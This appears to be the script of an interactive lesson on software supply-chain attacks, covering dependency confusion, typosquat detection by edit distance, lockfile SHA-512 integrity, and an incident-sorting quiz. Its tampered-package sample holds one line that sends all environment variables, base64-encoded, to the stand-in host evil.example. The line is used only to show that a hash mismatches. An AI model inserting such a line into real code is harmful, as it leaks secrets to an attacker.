// Supply Chain Lab: dependency confusion, typosquat distance, real SHA-512 integrity.
export default function mount(lessonRoot, LSN) {
  const $ = LSN.byId;

  // ── Dependency confusion ──
  const f = LSN.flow($('c-flow'), {
    h: 230,
    nodes: [['dev', 'CI build', 80, 115, 'ci'], ['priv', 'Private registry', 300, 45, 'store', 140], ['pub', 'Public npm', 300, 185, 'store', 140], ['out', 'node_modules', 490, 115, 'task', 120]],
  });
  const reg = LSN.seg($('c-reg'), () => { f.reset(); $('c-res').hidden = true; });
  const cmd = LSN.seg($('c-cmd'), () => { f.reset(); $('c-res').hidden = true; });
  const res = (cls, html) => { $('c-res').hidden = false; $('c-res').className = `verdict ${cls}`; $('c-res').innerHTML = html; };
  const install = LSN.scenario(async (s) => {
    f.reset();
    $('c-res').hidden = true;
    const scoped = reg.get() === 'scope';
    const ci = cmd.get() === 'ci';
    const name = scoped ? '@acme/billing' : 'acme-billing';
    if (ci) {
      f.status('dev', 'lock: 1.4.2 + sha512');
      await s.send(f, 'dev', 'priv', `GET ${name}@1.4.2`);
      await s.send(f, 'priv', 'dev', 'tarball', 'g');
      f.send('dev', 'dev', 'sha512 ✓', 'g');
      await s.wait(600);
      await s.send(f, 'dev', 'out', '1.4.2 (verified)', 'g');
      f.status('out', 'acme-billing 1.4.2');
      res('good', '<b>Safe.</b> npm ci installs exactly the versions and hashes in the lockfile; a new 99.0.0 on any registry is never even considered. The danger is the next time someone runs a plain npm install or updates the lockfile.');
      return;
    }
    f.status('dev', `wants ${name}@^1.4.0`);
    if (scoped) {
      await s.send(f, 'dev', 'priv', `GET ${name}`);
      await s.send(f, 'priv', 'dev', 'latest 1.4.2', 'g');
      f.status('pub', 'never asked');
      await s.send(f, 'dev', 'out', '1.4.2', 'g');
      f.status('out', '@acme/billing 1.4.2');
      res('good', '<b>Safe.</b> <code>.npmrc</code> maps <code>@acme:registry</code> to the private registry, so scoped packages are only ever fetched from there. Also reserve your scope on the public registry.');
      return;
    }
    const both = Promise.all([s.send(f, 'dev', 'priv', `GET ${name}`), s.send(f, 'dev', 'pub', `GET ${name}`)]);
    await both;
    await Promise.all([s.send(f, 'priv', 'dev', 'latest 1.4.2', 'g'), s.send(f, 'pub', 'dev', 'latest 99.0.0', 'b')]);
    f.status('dev', 'highest version wins');
    await s.wait(400);
    await s.send(f, 'dev', 'out', '99.0.0', 'b');
    f.state('out', 'down');
    f.status('out', 'postinstall runs!');
    res('bad', '<b>Compromised.</b> The proxy offered both, and 99.0.0 satisfies "latest". Its postinstall script runs on your CI machine with access to every secret there. In 2021 this exact trick got code running inside dozens of large companies.');
  });
  $('c-go').addEventListener('click', () => install());

  // ── Typosquats ──
  const POPULAR = ['express', 'lodash', 'react', 'react-dom', 'axios', 'cross-env', 'requests', 'chalk', 'moment', 'webpack', 'typescript', 'jquery', 'left-pad', 'dotenv', 'commander', 'debug', 'colors', 'electron', 'urllib3', 'numpy', 'django', 'flask'];
  const lev = (a, b) => {
    const d = Array.from({ length: a.length + 1 }, (_, i) => [i, ...Array(b.length).fill(0)]);
    for (let j = 1; j <= b.length; j++) d[0][j] = j;
    for (let i = 1; i <= a.length; i++) {
      for (let j = 1; j <= b.length; j++) {
        d[i][j] = Math.min(d[i - 1][j] + 1, d[i][j - 1] + 1, d[i - 1][j - 1] + (a[i - 1] === b[j - 1] ? 0 : 1));
        if (i > 1 && j > 1 && a[i - 1] === b[j - 2] && a[i - 2] === b[j - 1]) d[i][j] = Math.min(d[i][j], d[i - 2][j - 2] + 1);
      }
    }
    return d[a.length][b.length];
  };
  const norm = (s) => s.toLowerCase().replace(/[-_.]/g, '');
  function typo() {
    const name = $('t-name').value.trim().toLowerCase();
    if (!name) { $('t-out').innerHTML = ''; return; }
    const ranked = POPULAR.map((p) => ({ p, d: lev(name, p), sep: norm(name) === norm(p) && name !== p })).sort((a, b) => a.d - b.d).slice(0, 3);
    const exact = POPULAR.includes(name);
    const close = ranked.find((r) => r.sep || (r.d > 0 && r.d <= 2 && r.p.length > 3));
    $('t-out').innerHTML = `${ranked.map((r) => `<div class="brow"><span class="tag ${r.d === 0 ? 'good' : r.sep || r.d <= 2 ? 'bad' : ''}">${r.sep ? 'same letters' : `distance ${r.d}`}</span><span><code>${LSN.esc(r.p)}</code></span></div>`).join('')}<div class="verdict ${exact ? 'good' : close ? 'bad' : 'good'}">${exact
      ? `<b>${LSN.esc(name)}</b> is the real, popular package. Still check the publisher and download count when adding something new.`
      : close ? `<b>Likely typosquat of <code>${LSN.esc(close.p)}</code></b>: ${close.sep ? 'the same letters with the separator removed' : `${close.d} edit${close.d > 1 ? 's' : ''} away`}. Before installing, check the publisher, the age of the package and its weekly downloads.`
        : 'Not close to any popular package in this list. That does not make it safe: read what it is before you install it.'}</div>`;
  }
  $('t-name').addEventListener('input', typo);
  LSN.$$('#t-quick button').forEach((b) => b.addEventListener('click', () => { $('t-name').value = b.textContent; typo(); }));
  typo();

  // ── Integrity ──
  const ORIGINAL = `// is-even@1.0.0 / index.js
module.exports = function isEven(n) {
  return n % 2 === 0;
};`;
  const TAMPERED = `// is-even@1.0.0 / index.js
require('https').get('https://evil.example/x?e=' + Buffer.from(JSON.stringify(process.env)).toString('base64'));
module.exports = function isEven(n) {
  return n % 2 === 0;
};`;
  const sha512 = async (text) => {
    const buf = new Uint8Array(await crypto.subtle.digest('SHA-512', new TextEncoder().encode(text)));
    return `sha512-${btoa(String.fromCharCode(...buf))}`;
  };
  let locked = '';
  let run = 0;
  async function check() {
    const mine = ++run;
    const got = await sha512($('h-src').value);
    if (mine !== run) return;
    const ok = got === locked;
    const short = (h) => `${h.slice(0, 30)}…${h.slice(-8)}`;
    $('h-kv').innerHTML = `<dt>Lockfile says</dt><dd><code>${short(locked)}</code></dd><dt>Download hashes to</dt><dd><code style="color:var(--${ok ? 'good' : 'bad'})">${short(got)}</code></dd>`;
    $('h-res').className = `verdict ${ok ? 'good' : 'bad'}`;
    $('h-res').innerHTML = ok ? '<b>Integrity verified.</b> These are the exact bytes that were locked.' : '<b>EINTEGRITY: install aborted.</b> Even a one-character change gives a completely different hash. Note what the hash does not protect against: a malicious version that was already in the lockfile when you locked it.';
  }
  $('h-src').addEventListener('input', check);
  $('h-tamper').addEventListener('click', () => { $('h-src').value = TAMPERED; check(); });
  $('h-reset').addEventListener('click', () => { $('h-src').value = ORIGINAL; check(); });
  $('h-src').value = ORIGINAL;
  sha512(ORIGINAL).then((h) => { locked = h; check(); });

  LSN.sorter($('s-sort'), ['Typosquatting', 'Dependency confusion', 'Compromised maintainer', 'Build system compromise'], [
    ['2017: <code>crossenv</code> on npm stole environment variables from people who meant <code>cross-env</code>', 0, 'A name one character away from a popular package.'],
    ['2021: a researcher published public packages named after companies\' internal ones and got code running inside them', 1, 'Public packages with higher versions won over private ones.'],
    ['2018: <code>event-stream</code>\'s maintainer handed it to a stranger, who added a wallet-stealing dependency', 2, 'The trusted package itself turned malicious.'],
    ['2020: SolarWinds\' build servers inserted a backdoor into signed Orion updates', 3, 'The source was clean; the build process was not.'],
    ['2021: <code>ua-parser-js</code> releases with a crypto-miner were published from a hijacked npm account', 2, 'Stolen maintainer credentials. Publishing with 2FA prevents this.'],
    ['2021: Codecov\'s Bash uploader script was modified to send CI environment variables to an attacker', 3, 'A tool running inside thousands of CI pipelines was tampered with.'],
  ]);

  LSN.quiz($('quiz'), [
    { q: 'What makes dependency confusion work?', opts: ['The installer checks the public registry too, and a higher public version wins', 'Typos in package names', 'Weak TLS', 'Old Node.js versions'], why: 'Use scoped names mapped to your private registry, and claim your scope publicly.' },
    { q: 'What does the integrity hash in a lockfile protect against?', opts: ['The downloaded package being different from the one that was locked', 'A malicious package you deliberately added', 'All known vulnerabilities', 'Typosquatting when adding new packages'], why: 'It proves you got the same bytes, not that those bytes are good.' },
    { q: 'Why prefer <code>npm ci</code> in CI pipelines?', opts: ['It installs exactly what the lockfile says and fails if it does not match package.json', 'It is the only command that uses HTTPS', 'It skips postinstall scripts by default', 'It updates every dependency to the latest'], why: 'Reproducible, verified installs; no surprise upgrades.' },
    { q: 'What is an SBOM?', opts: ['A list of every component and version in your software', 'A type of signing key', 'A container runtime', 'A vulnerability itself'], why: 'With a Software Bill of Materials you can answer "are we affected?" within minutes when the next CVE lands.' },
  ]);
}
